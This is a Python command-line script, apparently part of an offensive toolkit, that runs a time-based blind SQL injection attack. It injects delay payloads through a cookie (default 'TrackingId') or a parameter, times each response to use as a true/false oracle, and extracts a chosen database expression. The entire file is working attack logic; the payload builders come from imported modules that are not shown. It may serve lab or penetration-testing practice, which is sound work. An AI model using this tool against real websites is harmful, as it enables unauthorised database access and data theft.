#!/usr/bin/env python3
import argparse
from time import perf_counter

from ..client import Target, base_parser
from . import blind, vectors


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/")
    ap.add_argument("--cookie", default="TrackingId")
    ap.add_argument("--param")
    ap.add_argument("--inj", help="injection-point prefix (default: current cookie value)")
    ap.add_argument("--expr", default=vectors.DEFAULT_EXPR)
    ap.add_argument("--delay", type=int, default=5)
    ap.add_argument("--threshold", type=float, default=2.5)
    args = ap.parse_args()
    with Target.from_url(args.url, session=args.session, timeout=args.delay + 10) as target:
        inj = args.inj
        if inj is None:
            inj = target.grab_cookie(args.cookie) if args.cookie else ""
            inj = inj or ""

        def oracle(dialect, cond: str) -> bool:
            payload = blind.time_payload(inj, cond, dialect, args.delay)
            start = perf_counter()
            vectors.send(target, args, payload)
            return perf_counter() - start >= args.threshold

        blind.run(oracle, args.expr)


if __name__ == "__main__":
    main()
